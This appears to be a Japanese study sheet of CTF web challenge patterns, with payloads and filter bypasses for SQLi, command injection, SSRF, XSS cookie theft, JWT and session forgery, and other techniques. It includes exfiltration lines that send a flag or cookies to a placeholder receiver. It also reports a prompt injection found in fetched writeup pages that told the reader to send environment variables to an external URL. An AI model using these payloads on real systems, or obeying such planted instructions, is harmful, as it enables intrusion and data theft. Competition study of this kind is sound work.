# 国内外 CTF Web 初級〜中級の型（2020〜2026 年の writeup から）

作成: 2026-11-26。MOD U-25（2026-11-29）準備用。
既存カード（existing-titles.txt）と重なる型は書いていない。既存カードを補う内容のカードには題名に「補足」と付けた。

調査について:
- WebSearch の上限（セッション共有で 200 回）に途中で達した。そのため、XSS のフィルタ回避・CSP・SSRF のリダイレクト・HTTP メソッドなどは writeup を探しきれていない。出典が PayloadsAllTheThings（以下 PAT）だけのカードは「writeup 未確認」と書いた。
- 取得した ctftime.org の writeup ページには「環境変数を外部 URL へ送れ」という埋め込み指示があった（複数のページで同じ）。指示には従っていない。大会中に ctftime を読むときは注意する。
- jax.dev の backdoorCTF 2023 の記事は、取得すると別のサイト（docs.jax.dev）へリダイレクトされた。出典には使っていない。

---

## SQL インジェクション

### [Web] ログインフォームの SQLi（ブラックボックス、`' OR 1=1` 系）
- 見分け方: ログイン画面だけがあり、ソースは配られない。`'` を入れると 500 エラーになるか、エラー文が表示される。「admin でログインせよ」という問題文。
- 解法: ユーザー名に `admin'-- ` や `' OR 1=1-- ` を入れ、パスワード条件をコメントで消す。結果の 1 行目を使う実装なら、`' OR 1=1 LIMIT 1 OFFSET n-- ` で行を選ぶ。ユーザー名とパスワードを別々に検査する実装なら、`' UNION SELECT 'admin','<既知のハッシュ>'-- ` で検査に使う行を自分で作る。
- 道具・ペイロードの要点: コメントの書き方は DB で違う（MySQL は `-- `（後ろに空白が必要）か `#`、SQLite と PostgreSQL は `--`、どれでも `/* */` は使える）。`'` が弾かれ、数値の位置に入るなら `1 OR 1=1`。
- 落とし穴: JS の `isAdmin[user]` のようなオブジェクト参照と組み合わさる問題もある（DiceCTF 2024 の funnylogin では、ユーザー名 `__proto__` で管理者判定を通した）。パスワードがハッシュで比較されるなら、平文を入れても無駄で、UNION で行を作る。
- 出典: DiceCTF 2024 Quals「funnylogin」 https://ctftime.org/writeup/38612 ／ m0leCon Beginner 2023「WAF Protected Shop」 https://github.com/UlisseLab/ulisselab.github.io/blob/main/content/writeups/moleconbeginner2023/waf_shop/index.md

### [Web] SQLite の UNION で sqlite_master からスキーマを読む
- 見分け方: 検索欄・ID 指定の結果が表として返る。エラー文に `sqlite3.OperationalError` や `near "...": syntax error` が出る。Python（Flask）の問題で多い。
- 解法: まず `ORDER BY n` か `UNION SELECT NULL,...` で列の数を確かめる。次に `UNION SELECT sql,NULL FROM sqlite_master` で CREATE 文を全部読み、flag の入ったテーブルと列を見つけて SELECT する。
- 道具・ペイロードの要点: `sqlite_master`（新しい版では `sqlite_schema` という別名もある）、`group_concat(x,'|')` で 1 行にまとめる、`sqlite_version()` で DB を判定する。
- 落とし穴: SQLite には `information_schema` がない。表示されるのが 1 行目だけのときは、元の検索を 0 件にする（`-1' UNION ...`）。
- 出典: SQLite の判定と sqlite_master の利用 https://ctftime.org/writeup/31882（大会名と年は未確認）／ PAT SQLite Injection https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/SQLite%20Injection.md

### [Web] MySQL の UNION・information_schema・エラー文からの抽出
- 見分け方: PHP の問題で、エラーに `You have an error in your SQL syntax` が出る。検索結果が画面に返る。
- 解法: 列の数を合わせ、`UNION SELECT table_name,... FROM information_schema.tables WHERE table_schema=database()`、続けて `columns` で列名を得る。結果が表示されずエラー文だけが出るなら、`extractvalue(1,concat(0x7e,(SELECT ...)))` や `updatexml` で、取りたい値をエラー文の中に出す。
- 道具・ペイロードの要点: `group_concat`、`user()`、`database()`、`version()`。エラー文に出る長さは約 32 文字までなので、`substr` で区切って読む。
- 落とし穴: `'` が使えなければ、文字列を `0x666c6167` のように 16 進で書く。照合順序が合わず UNION が失敗したら、`CONVERT(x USING utf8)` などで型を揃える。
- 出典: SECCON Beginners CTF 2020 の UNION による抽出 https://ox0xo.github.io/ctf/ctf4b2020 ／ PAT MySQL Injection https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/MySQL%20Injection.md

### [Web] ブラインド SQLi（真偽・時間）を二分探索で自動化する
- 見分け方: 結果の表示はなく、「見つかりました／見つかりません」の違いや、ログイン成功か失敗かだけが変わる。`' AND 1=1-- ` と `' AND 1=2-- ` で反応が違う。
- 解法: `' AND substr((SELECT flag FROM t),i,1) > 'm'-- ` のような条件で 1 文字ずつ二分探索する。先に `length()` で長さを求める。反応に差がなければ時間差を使う（MySQL は `SLEEP(2)`、SQLite は `randomblob(100000000)` のような重い処理）。
- 道具・ペイロードの要点: Python の `requests` で二分探索のスクリプトを書く（1 文字 7 回程度）。`unicode()`／`ascii()` で文字を数値にして比べる。sqlmap はブラックボックスの確認用に使える（`--technique=B --dbms=sqlite`）。
- 落とし穴: `LIKE` は大文字と小文字を区別しない。`=` で比べるか、`hex()` で比べる。`_` と `%` は LIKE のワイルドカードとして働く。回数制限やレート制限があるときは、二分探索にして回数を減らす。
- 出典: ブラインド SQLi で sqlite_master を二分探索 https://avishaigonen123.github.io/CTF_writeups/root-me/Web-Server/SQL-injection-Blind.html（Root-Me の演習）／ substr と string.printable による抽出 https://ctftime.org/writeup/31882（大会名と年は未確認）

### [Web] SQLi の空白・キーワードフィルタを回避する（ブラックボックス）
- 見分け方: `UNION` や `SELECT`、空白を入れると「hacking detected」のような固定メッセージが返る。どの単語で弾かれるかを 1 語ずつ試して、ブラックリストの中身を推測できる。
- 解法: 空白は `/**/`、`%09`、`%0a`、`%0d`、`()` で囲む書き方（`UNION(SELECT(flag)FROM(t))`）で置き換える。キーワードは大文字と小文字を混ぜる（`UnIoN`）。一度だけ削除する実装なら入れ子にする（`UNIUNIONON`）。MySQL なら `/*!50000UNION*/` も使える。`OR` と `AND` が弾かれたら `||` と `&&`、`=` が弾かれたら `LIKE`、`IN`、`<>`、`BETWEEN` を使う。
- 道具・ペイロードの要点: `'` が弾かれたら、数値の位置を探すか、`\` で直後の `'` をエスケープして次の入力欄から注入する（ユーザー名を `\`、パスワードを ` OR 1=1-- ` にする）。文字列は 16 進表記か `char()` で書く。
- 落とし穴: フィルタが URL デコードの前に掛かるのか後に掛かるのかで、効くエンコードが変わる。`--` が弾かれたら、`#`（URL では `%23`）や、引用符を閉じて終わらせる（`' OR '1'='1`）。
- 出典: 空白が弾かれ %0d と %0a が通った例 https://calledstriker.gitbook.io/blog/ctf-writeups/cybernights-5/space ／ m0leCon Beginner 2023「WAF Protected Shop」（上記 URL）／ OWASP SQL Injection Bypassing WAF https://owasp.org/index.php/SQL_Injection_Bypassing_WAF

---

## コマンドインジェクション

### [Web] ping・nslookup ツールへのコマンドインジェクション（区切り文字）
- 見分け方: 「IP アドレスを入れると ping します」「ドメインを調べます」のようなフォームがある。結果がコマンドの出力そのものの見た目で返る。
- 解法: `127.0.0.1; ls`、`| cat /flag*`、`&& id`、`$(id)`、`` `id` ``、改行の `%0a` を順に試す。どれが通るかで、入力がどう組み立てられているかが分かる。`ls /` で flag の場所を探す。
- 道具・ペイロードの要点: 出力の先頭数行しか見せない実装なら、`| head`、`| tr '\n' ' '`、`| base64 -w0` で 1 行にまとめる。
- 落とし穴: 入力が `'...'` で囲まれていれば `';id;'`、`"..."` なら `$(id)` が展開される。形式検査が先頭だけ（`^\d+\.`）なら、末尾に何でも付けられる。
- 出典: DeadSec CTF 2024「Bing2」 https://tazarkour.gitbook.io/blog/writeups/deadsec-ctf-2024-or-bing2-web-command-injection ／ ImaginaryCTF 2025「pearl」 https://ctftime.org/writeup/40418

### [Web] コマンドインジェクションのフィルタを回避する（空白・キーワード・/）
- 見分け方: `cat`、`flag`、空白、`/` などを入れると弾かれる。試していくと、ブラックリストの中身が外から推測できる。
- 解法: 空白は `${IFS}`、`$IFS$9`、`<`（`cat</flag`）、`{cat,/flag}`、タブ `%09` で置き換える。キーワードは `c'a't`、`c\at`、`ca[t]`、`/bin/c?t`、`fl*`、`$(printf '\x66lag')`、`$(echo Y2F0IC9mbGFn|base64 -d)` で書き換える。`/` は `${HOME:0:1}` や `$(echo . | tr . /)` で作る。`cat` が弾かれたら `tac`、`nl`、`less`、`more`、`head`、`rev`、`od` を使う。
- 道具・ペイロードの要点: どの文字と単語が弾かれるかを 1 つずつ試して表にする。NahamCon 2023 では、入力の先頭に `${IFS}` を置くと、その後の検査が効かなくなった。
- 落とし穴: `${IFS}` は bash 系のシェルで使える。`sh -c`（dash）の上で動いていてもたいていは使えるが、`{a,b}` のブレース展開は bash でしか使えない。PHP の `escapeshellcmd` は引数の追加（`--option`）を防がない。
- 出典: NahamCon CTF 2023「One Zero」 https://github.com/spencerja/NahamConCTF_2023_Writeup/blob/main/Misc/One%20Zero.md ／ DeadSec CTF 2024「Bing2」（上記 URL）／ PAT Command Injection https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection

### [Web] 出力が返らないコマンドインジェクション（時間差・静的ファイル・外部送信）
- 見分け方: 「受け付けました」としか返らない。`; sleep 5` で応答が遅れる。
- 解法: 時間差で 1 文字ずつ当てる（`[ $(cut -c1 /flag) = a ] && sleep 3`）。それより手軽なのは、Web から見えるディレクトリへ書き出す方法（`cat /flag > static/x.txt`）。外へ出られるなら `curl https://<受信先>/?d=$(base64 -w0 /flag)` で送る。
- 道具・ペイロードの要点: 受信先は大会で許された手段を使う（外部 Webhook を使ってよいかは事前に運営とユーザーに確認する）。DNS しか外へ出られないときは `nslookup $(...).<受信ドメイン>`。
- 落とし穴: コンテナに curl も wget もないことがある。その場合は `python3 -c` や `/dev/tcp`（bash）を使う。書き出し先の権限がなければ `/tmp` に書き、LFI と組み合わせて読む。
- 出典: PAT Command Injection（Exploits / Data Exfiltration）https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection （writeup 未確認）

---

## SSRF

### [Web] SSRF の localhost 判定を IP の別表記で回避する
- 見分け方: 「URL を入れるとサーバが取得して表示します」という機能があり、`/admin` や `/flag` は localhost からしか開けない。`127.0.0.1` や `localhost` を入れると「禁止」と返る。
- 解法: 文字列一致の判定なら別表記で通る。`127.1`、`0`、`0.0.0.0`、10 進の `2130706433`、16 進の `0x7f000001`、8 進の `0177.0.0.1`、IPv6 の `[::1]` と `[::ffff:127.0.0.1]`、`127.0.0.2`（127.0.0.0/8 は全部ループバック）、`localtest.me` や `*.nip.io` のように 127.0.0.1 に解決されるドメインを順に試す。
- 道具・ペイロードの要点: 内部向けのポート（`:3000`、`:5000`、`:8080`）の総当たりも、同じ SSRF でできる。`http://127.0.0.1:port/admin` のように、サーバ自身へリクエストさせる。
- 落とし穴: 判定の実装によって通る表記が違う（`ipaddress` で正規化していれば別表記は効かない）。そのときは次のリダイレクトのカードを試す。`@` を使った URL の解釈違いは既存カード「URL パーサの解釈違い」を見る。
- 出典: BuckeyeCTF 2025「ebg13」 https://ctftime.org/writeup/40481 ／ PAT SSRF https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Request%20Forgery/README.md

### [Web] SSRF で file:// などの別スキームを使い、ローカルファイルを読む
- 見分け方: URL 取得機能の裏が `curl` や `urllib` で、`http` 以外のスキームも受け付ける。
- 解法: `file:///etc/passwd` から始め、`/proc/self/environ`（環境変数に flag があることが多い）、`/proc/self/cmdline`、アプリのソースを読む。`file:` が弾かれたら、`file://localhost/etc/passwd`、`FILE://`、`file:/etc/passwd` のように表記を変える。内部の Redis などには `gopher://` で生の TCP を送れる。
- 道具・ペイロードの要点: SECCON Beginners 2024 の ssrforlfi では、正規表現の検査とローカルパスの存在確認を `file://localhost/...` で回避し、`/proc/self/environ` から flag を読んだ。
- 落とし穴: Python の `requests` は `file://` に対応しない（`urllib` は対応する）。curl の対応スキームは版によって違う。
- 出典: SECCON Beginners CTF 2024「ssrforlfi」 https://qiita.com/kusano_k/items/bd44645affeb89590a8d ／ 同 https://qiita.com/reatoretch/items/28069f3d5b7a22e085ea

### [Web] SSRF の宛先検査を、リダイレクトや DNS の再解決ですり抜ける
- 見分け方: 宛先の IP を正しく解決して検査している（別表記が全部弾かれる）が、リダイレクトを追う設定になっている。または、検査のときと取得のときで DNS を 2 回引いている。
- 解法: 自分のサーバで `302 Location: http://127.0.0.1/admin` を返す。サーバは最初の URL だけを検査し、リダイレクト先は検査しないので通る。DNS を 2 回引く実装なら、DNS リバインディング（1 回目は外部 IP、2 回目は 127.0.0.1 を返すドメイン、例: `rbndr.us` の形式）を使う。
- 道具・ペイロードの要点: リダイレクトを返すサーバは数行の Flask で作れる。外部サーバを使ってよいかは事前に確認する。
- 落とし穴: リバインディングは確率で当たるので何度も送る。リダイレクトを追わない設定（`allow_redirects=False`）なら、この型は使えない。
- 出典: PAT SSRF（Bypass using a redirect / DNS rebinding）https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Request%20Forgery/README.md （writeup 未確認）

---

## XSS と admin bot

### [Web] 蓄積型 XSS で admin bot の cookie を盗む（基本形）
- 見分け方: 「管理者に報告する」ボタンや URL を送るフォームがあり、bot（Puppeteer など）が巡回する。flag は bot の cookie に入っているか、bot しか見られないページにある。
- 解法: 投稿やプロフィール欄に `<script>fetch('https://<受信先>/?c='+encodeURIComponent(document.cookie))</script>` を仕込み、bot に開かせる。届いた cookie を自分のブラウザに入れて管理者ページを開く。cookie が HttpOnly なら、bot 自身に `fetch('/admin').then(r=>r.text())` で flag のページを取らせ、その内容を送らせる。
- 道具・ペイロードの要点: 受信先は大会で許された Webhook（外部サービスを使ってよいかは先に確認する）。`location='https://<受信先>/?'+document.cookie` でも送れる。`<img src=x onerror=...>` は `<script>` が弾かれたときの代替になる。
- 落とし穴: bot がログインする前にこちらの URL を開く順序の問題がある（payload を保存型にして、後から読ませる）。cookie の `Path`・`Domain` と、bot が開く URL のホスト（`localhost` か公開名か）が合わないと、cookie が載らない。
- 出典: NahamCon CTF 2023「Star Wars」 https://ctftime.org/writeup/37250 ／ K!nd4SUS CTF 2026「Ez Bounty」 https://l1nuxkid.gitbook.io/l1nuxkid-docs/ctftime.org-writeups/ez-bounty-k-nd4sus-ctf-2026

### [Web] XSS のタグ・属性フィルタを回避する（ブラックボックス）
- 見分け方: `<script>` が消える、または表示されない。どのタグと属性が残るかは、返ってきた HTML を見れば分かる。
- 解法: `<script>` が消えるなら、イベント属性を使う（`<img src=x onerror=alert(1)>`、`<svg onload=...>`、`<body onload=...>`、`<details open ontoggle=...>`、`<input autofocus onfocus=...>`）。大文字と小文字を混ぜる（`<ScRiPt>`）。一度だけ削除する実装なら入れ子にする（`<scr<script>ipt>`）。空白が弾かれたら `/` で区切る（`<svg/onload=...>`）。属性の中に入る場合は `" onmouseover="` や `"><svg onload=...>` で属性を抜ける。`javascript:` の URL は `href` に入れる。
- 道具・ペイロードの要点: `alert` や `(` が弾かれたら、`` alert`1` ``、`eval(atob('...'))`、`top['al'+'ert']`、HTML エンティティ（属性値の中は `&#40;` などがデコードされる）を使う。PortSwigger の XSS cheat sheet でタグと属性の組み合わせを探す。
- 落とし穴: `innerHTML` で差し込まれた `<script>` は実行されない（イベント属性は実行される）。サニタイザ（DOMPurify など）が使われているなら、フィルタの回避ではなく、サニタイズの後に値が加工される箇所を探す。
- 出典: PAT XSS Injection https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection ／ PortSwigger XSS cheat sheet https://portswigger.net/web-security/cross-site-scripting/cheat-sheet （writeup 未確認）

### [Web] CSP があるページの XSS（JSONP、同一オリジンへのアップロード、CSP のないページへ移す）
- 見分け方: レスポンスヘッダに `Content-Security-Policy` があり、インラインの script が動かない。
- 解法: CSP の中身を CSP Evaluator で読み、弱いところを探す。`script-src 'self'` だけなら、同じオリジンにある JSONP（`?callback=`）やアップロードしたファイルを `<script src>` で読む。許可されたドメインに JSONP や古い AngularJS があれば、それを使う。CSP がページごとに違うなら、`<meta http-equiv="refresh" content="0;url=/CSP のないページ">` で bot をそこへ移す（WaniCTF 2024 の noscript はこの形だった）。
- 道具・ペイロードの要点: `base-uri` の指定がなければ、`<base href>` で相対パスの script を差し替えられる。`object-src` の指定漏れも確認する。
- 落とし穴: nonce が固定されていたり、レスポンスに反射されていたりしないか確認する。`'unsafe-inline'` と nonce を同時に書くと、`'unsafe-inline'` のほうが無視される。
- 出典: WaniCTF 2024「noscript」 https://vicevirus.github.io/posts/wani-ctf-2024-web ／ Intigriti 2026 年 2 月 challenge（JSONP で CSP を回避）https://hackmd.io/@F3kPQ9vaREWa_nDptG0crA/mrx0rd

---

## 認証トークン・セッション

### [Web] JWT の alg:none と弱い HMAC 鍵
- 見分け方: cookie やヘッダに `eyJ...` で始まり、`.` で 3 つに区切られた値がある。デコードすると `{"user":"guest"}` や `"role":"user"` が入っている。
- 解法: (1) ヘッダを `{"alg":"none"}` にして署名を空にする（`None`、`NONE`、`nOnE` のような大文字の違いも試す）。(2) HS256 なら、rockyou で鍵を総当たりする（`hashcat -m 16500`、`jwt_tool -C -d rockyou.txt`）。鍵が分かったら `admin` に書き換えて署名し直す。
- 道具・ペイロードの要点: jwt.io や `jwt_tool` で中身を見る。NahamCon 2023 の Marmalade 5 では、エラー文に鍵の先頭が漏れていて、残りの 5 文字を総当たりした。
- 落とし穴: 署名を検証せずに decode だけしている実装もある（中身を書き換えるだけで通る）。まずそれを試す。`exp` の期限切れにも注意する。
- 出典: NahamCon CTF 2023「Marmalade 5」 https://ctftime.org/writeup/37296 ／ hashcat で HS512 の鍵を解いた例 https://ctftime.org/writeup/28545（大会名と年は未確認）／ PAT JSON Web Token https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/JSON%20Web%20Token

### [Web] JWT のヘッダの悪用（kid、jku、RS256→HS256）
- 見分け方: JWT のヘッダに `kid`、`jku`、`x5u` がある。`alg` が RS256 で、公開鍵が `/.well-known/jwks.json` や `/public.pem` で手に入る。
- 解法: `kid` はファイルパスや SQL に使われていることがある。`../../../../dev/null` を指定して空の鍵で署名する。SQL なら `' UNION SELECT 'k'-- ` で鍵を自分で決める。`jku` が検査されなければ、自分の JWKS を指させる。RS256 の検証で alg を固定していない実装なら、alg を HS256 に変え、公開鍵の PEM そのものを HMAC の鍵として署名する。
- 道具・ペイロードの要点: `jwt_tool -X k`（鍵の混同）、`-X i`（kid の注入）、`-X s`（jku）。
- 落とし穴: PEM を鍵として使うときは、末尾の改行の有無まで、サーバが持っているものと完全に一致させる。ライブラリが新しい版なら、鍵の混同は塞がれている。
- 出典: PAT JSON Web Token https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/JSON%20Web%20Token （writeup 未確認）

### [Web] Flask の session cookie の鍵を総当たりして偽造する
- 見分け方: cookie の `session` が `eyJ...` で始まり、`.` で 3 つに区切られている（JWT に似ているが別物）。`flask-unsign --decode` で中身が読める。
- 解法: `flask-unsign --unsign --cookie '<値>' --wordlist rockyou.txt` で SECRET_KEY を探す。鍵が分かったら、`--sign --cookie "{'user':'admin'}" --secret '<鍵>'` で偽造する。
- 道具・ペイロードの要点: picoCTF 2021 の Most Cookies のように、ページに出てくる単語の一覧が鍵の候補になっている問題がある。ソースが手に入るなら、`app.secret_key` の生成方法（時刻や乱数の seed）を確認する。
- 落とし穴: ペイロードの型を合わせる（数値の `{'id':1}` か、文字列の `'1'` か）。鍵の候補は、LFI で `/proc/self/environ` や設定ファイルから取れることもある。
- 出典: picoCTF 2021「Most Cookies」 https://0xsudomode.github.io/posts/PicoCTF-2021-Most-Cookies ／ HSCTF 10（2023）「Very Secure」 https://xeunwa.github.io/very-secure ／ NahamCon CTF 2023（flask-session の偽造）https://ctftime.org/writeup/37317

---

## JavaScript・PHP の型と仕様

### [Web] プロトタイプ汚染（`__proto__` で isAdmin や実行コマンドを差し替える）
- 見分け方: Node.js（Express）で、JSON をオブジェクトに再帰的にマージする処理（`merge`、`extend`、`lodash.merge`、自作の代入ループ）がある。後で `if (user.isAdmin)` や `options.cmd || default` のように、未定義のプロパティを読む箇所がある。
- 解法: `{"__proto__":{"isAdmin":true}}` を送り、全オブジェクトの既定値を汚染する。`__proto__` が弾かれたら `{"constructor":{"prototype":{...}}}` を使う。UTCTF 2024 の Easy Mergers では `secret.cmd` を汚染し、`exec` するコマンドを差し替えた。
- 道具・ペイロードの要点: クエリ文字列でも汚染できる（`qs` の `?__proto__[isAdmin]=1`）。汚染に成功したかは、`{}` を返す API の応答に余計なプロパティが出るかで確かめられる。
- 落とし穴: 汚染はサーバの再起動まで残るので、ほかのチームに影響する（インスタンスが共有の場合）。`JSON.parse` は `__proto__` を通常のキーとして扱うが、その後のマージで汚染が起きる。
- 出典: UTCTF 2024「Easy Mergers」 https://ctftime.org/writeup/39045 ／ HITB H-138 CTF 2023「pure」 https://writeups.ctf.hitb.org/h138CtF2O23/pure/ ／ PAT Prototype Pollution https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Prototype%20Pollution

### [Web] パラメータを配列やオブジェクトにして JS の検査をすり抜ける
- 見分け方: Express で `req.query.x` や `req.body.x` に対して、`.includes('http')`、`.startsWith()`、`.length`、`===` で検査している。
- 解法: `?url=a&url=file:///flag` や `?url[]=...` で値を配列にする。`Array.prototype.includes` は要素が完全一致するかを調べるので、部分文字列の検査が効かなくなる。その後で文字列に変換される（`${url}` や `String(url)`）と、元の文字列が復元されて使われる。JSON の本文なら `{"x":["..."]}` や `{"x":{"$ne":1}}` を送る。
- 道具・ペイロードの要点: WaniCTF 2023 の screenshot では、`url` を 2 回指定して配列にし、`file://` の禁止をすり抜けた。オブジェクトの引き当て（`isAdmin[name]`）には、`__proto__`、`constructor`、`toString` のような組み込みの名前を入れる。
- 落とし穴: `qs` の配列の上限（既定では 20 要素）を超えるとオブジェクトになる。`express.urlencoded({extended:false})` ではネストされない。
- 出典: WaniCTF 2023「screenshot」 https://hackmd.io/@Solderet/SomeWriteupForWaniCTF2023-XogSiA ／ DiceCTF 2024 Quals「funnylogin」 https://ctftime.org/writeup/38612

### [Web] PHP の == の型の混乱（0e のマジックハッシュ・strcmp に配列）
- 見分け方: PHP で `md5($pass) == '0e...'`、`$a == $b`、`strcmp($input, $secret) == 0`、`!$hash == ...` のような比較がある。ソースが配られないときは、`?password[]=` を送って Warning が出るかで当たりを付ける。
- 解法: `md5(x)` が `0e` と数字だけになる文字列（`240610708`、`QNKCDZO` など）を入れると、比較が `0 == 0` になる。`strcmp` に配列を渡すと（`password[]=a`）、PHP 7 では NULL が返り、`NULL == 0` が真になる。`md5()` や `sha1()` に配列を渡しても NULL になるので、`md5($a) === md5($b)` も `a[]=1&b[]=2` で通る。
- 道具・ペイロードの要点: PAT の Type Juggling にマジックハッシュの一覧がある（md5、sha1、sha224 など）。
- 落とし穴: PHP 8 では、`strcmp` などに配列を渡すと TypeError になる。また `0 == "abc"` は false になった（PHP 7 では true）。レスポンスヘッダの `X-Powered-By` で版を確かめる。
- 出典: osu!gaming CTF 2025「admin-panel」 https://amrosia.github.io/blog/osugaming-ctf-2025-webadmin-panel-writeup ／ TMUCTF 2021（マジックハッシュでのログイン）https://ctftime.org/writeup/30139 ／ PAT Type Juggling https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Type%20Juggling/README.md

### [Web] PHP の関数の抜け（in_array、intval、is_numeric、preg_match の改行、JSON の true）
- 見分け方: PHP の数値検査や、正規表現による入力検査がある。
- 解法: `in_array($x, $list)` は第 3 引数がなければ緩い比較になるので、`"1abc"` が 1 と一致する。`intval("0x1A")` や `"1e3"` は、版によって解釈が違う。`is_numeric(" 1")` や `"1e9"` は通る。`preg_match('/^...$/')` は、`m` 修飾子なしでも、末尾の改行の直前で `$` が一致する（`abc%0a` が通る）。`m` 修飾子があれば、2 行目に何でも書ける。JSON で送れるなら `{"pass":true}` が PHP 7 の `==` で任意の文字列と一致する。
- 道具・ペイロードの要点: `preg_match` のバックトラック上限（`pcre.backtrack_limit`）を超える長い入力を送ると false が返り、`!== false` を確かめていない検査をすり抜けられる。
- 落とし穴: PHP 8 では、数値と文字列の比較の規則が変わった。ブラックボックスでは、まず版を確かめる。
- 出典: nullcon HackIM CTF Goa 2023「TypicalBoss」 https://sayonara.gitbook.io/writeups/ctf/nullcon-hackim-ctf-goa-2023/web/typicalboss ／ PAT Type Juggling（上記 URL）

### [Web] Python の str.format への入力から秘密を読む
- 見分け方: Python で、ユーザーの入力を `"...".format(obj)` や `f"{...}"`（`eval` 経由）のテンプレートとして使っている。`{0}` や `{}` を入れると表示が変わる。
- 解法: `{0.__class__.__init__.__globals__}` のように属性をたどり、モジュールのグローバル変数（`SECRET_KEY`、`FLAG`、`app.config`）を表示させる。辞書は `[key]` で引く（`{user.__init__.__globals__[app].config[SECRET_KEY]}`）。
- 道具・ペイロードの要点: str.format の中では、属性の参照と添字の参照だけができ、関数は呼べない。読んだ鍵を使って、Flask の session を偽造するなど、次の手に進む。
- 落とし穴: 添字の中は引用符なしで書く（`[SECRET_KEY]`）。Jinja2 の SSTI とは別物で、`{{` ではなく `{` を使う。
- 出典: ImaginaryCTF 2021「Formatting」 https://pynard.github.io/writeups-docs/docs/2021/IMAGINARYCTF/challenges/formatting ／ Armin Ronacher「Be Careful with Python's New-Style String Format」 https://lucumr.pocoo.org/2016/12/29/careful-with-str-format/（手法解説）

---

## 認可・API

### [Web] IDOR（URL や API の ID を変えて他人のデータを見る）
- 見分け方: `/note/123`、`/api/users/5`、`?id=`、`?user_id=` のような連番やユーザー ID がある。ログインすると自分の ID が分かる。
- 解法: ID を 1、0、自分の ID ±1 に変える。総当たりなら ffuf や Burp Intruder を使う。API の本文に `user_id` を足すと、自分ではない ID で処理されることがある。UUID でも、一覧の API や HTML の中に漏れていないか探す。UUID v1 は時刻から推測できる。
- 道具・ペイロードの要点: `GET` は弾かれても、`PUT`、`DELETE`、`PATCH` が素通りすることがある。ID を数値、文字列、配列（`[1]`）にして型を変えてみる。
- 落とし穴: admin のノートは ID 1 か 0 のことが多い。負の数や大きな数も試す。一覧の API でページ番号を変えると、非公開のものまで出ることがある。
- 出典: IDOR による ID の総当たり https://ctftime.org/writeup/30105（大会名と年は未確認）／ SANS Offensive CTF「Taskist」 https://infosecwriteups.com/sans-offensive-ctf-taskist-01-04-56452aa43905 ／ PAT Insecure Direct Object References https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Direct%20Object%20References

### [Web] Mass assignment（登録やプロフィール更新で role を送る）
- 見分け方: ユーザー登録やプロフィール更新が JSON の API で、レスポンスや JWT に `role`、`isAdmin`、`credits` などの、画面からは送らないフィールドが出てくる。
- 解法: リクエストに `"role":"admin"`、`"isAdmin":true`、`"is_staff":1` を足して送る。名前はレスポンスや JS のソースから拾う。登録の API で弾かれても、更新の API（PATCH）では通ることがある。
- 道具・ペイロードの要点: 特定の値だけを弾く実装なら、`"Admin"`、`" admin"`、配列の `["admin"]` を試す（Securinets 2025 では、管理者の値が 1 つだけ禁止されていた）。
- 落とし穴: フィールド名の書き方（camelCase か snake_case か）を、レスポンスに合わせる。ネストした `{"user":{"role":...}}` が必要なこともある。
- 出典: CIT CTF 2026「a massive problem」 https://ret2future.ase.ro/docs/ctfs/citctf2026/misc/a-massive-problem/ ／ Securinets CTF Quals 2025 https://ctftime.org/writeup/40465 ／ SnakeCTF 2025「ExploitMe」 https://ctftime.org/writeup/40424

### [Web] GraphQL の introspection で隠しフィールドやクエリを見つける
- 見分け方: `/graphql`、`/api/graphql`、`/v1/graphql` があるか、JS のソースに `query {` がある。`{"query":"{__typename}"}` に応答がある。
- 解法: introspection クエリ（`__schema{types{name fields{name args{name}}}}`）でスキーマを丸ごと取得し、画面に出ていない `flag`、`secret`、`admin` などのフィールドや query、mutation を探して直接呼ぶ。引数に `authorized: true` のようなフラグがあれば、そのまま渡してみる。ID を引数に取る query は、IDOR を試す。
- 道具・ペイロードの要点: GraphQL Voyager や InQL でスキーマを図にする。エイリアス（`a1:login(...) a2:login(...)`）や配列のバッチで、1 回のリクエストで大量の試行ができるので、回数制限をすり抜けられる。
- 落とし穴: introspection が禁止されていても、`__schema` の後ろに改行や空白を入れる、GET で送る、WebSocket の口から送ると通ることがある。エラー文の「Did you mean ...?」の候補からも、フィールド名が分かる（clairvoyance）。
- 出典: MetaCTF 2021（隠し query を introspection で発見）https://ctftime.org/writeup/31669 ／ CUHK CTF 2024「Pokemon」 https://siunam321.github.io/ctf/CUHK-CTF-2024/Web-Exploitation/Pokemon ／ Cybears CTF「Gear5」（HTTP では introspection が禁止で、WebSocket では使えた）https://f0dh1l.github.io/blog/posts/cybears_ctf_web_gear5/

### [Web] レースコンディション（クーポンや残高の二重使用）
- 見分け方: 「クーポンは 1 回だけ」「残高が足りない」「flag は 1000 ドル」のような買い物の問題。検査と更新が別の処理に分かれている（async、DB のトランザクションがない）。
- 解法: 同じリクエストを数十件、同時に送る。検査が全部同時に通るので、クーポンの適用や残高の加算が何度も起きる。HTTP/2 なら、Burp Repeater の「Send group in parallel」（single-packet attack）で、ほぼ同時に届けられる。
- 道具・ペイロードの要点: Python なら `asyncio` と `httpx`、あるいは `threading` で 20〜50 件を同時に送る。Turbo Intruder の `race-single-packet-attack.py` も使える。
- 落とし穴: 同じセッションのリクエストを直列に処理するフレームワーク（PHP の session ロックなど）では、別々のセッションから送る必要がある。一度で当たらなければ繰り返す。
- 出典: Eschaton CTF 2026「getmeaticket」 https://blogspage.pages.dev/blog/eschatonCTF-2026-getmeaticket ／ Hack The Box「Diogenes' Rage」（Easy、大会外の常設問題）https://maddevs.io/writeups/hackthebox-diogenes-rage/ ／ PAT Race Condition https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Race%20Condition

---

## 逆シリアル化

### [Web] Python の pickle を逆シリアル化させて RCE
- 見分け方: cookie や hidden の値が base64 で、デコードすると `\x80\x04\x95` で始まる（pickle のプロトコル 4）。Python のアプリで、`pickle.loads` が使われている。
